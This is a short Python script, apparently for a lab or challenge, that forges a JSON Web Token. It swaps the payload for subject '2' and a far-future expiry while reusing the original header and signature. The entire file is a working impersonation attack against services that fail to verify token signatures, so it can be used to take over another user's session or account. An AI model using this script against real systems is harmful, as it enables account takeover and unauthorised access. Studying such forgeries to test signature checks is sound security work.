"""Change the user in a token, but keep the old signature."""

import json
import sys
from base64 import urlsafe_b64encode

header, content, signature = sys.argv[1].split(".")
new = json.dumps({"sub": "2", "exp": 4_000_000_000}).encode()
print(header, urlsafe_b64encode(new).decode().rstrip("="), signature, sep=".")
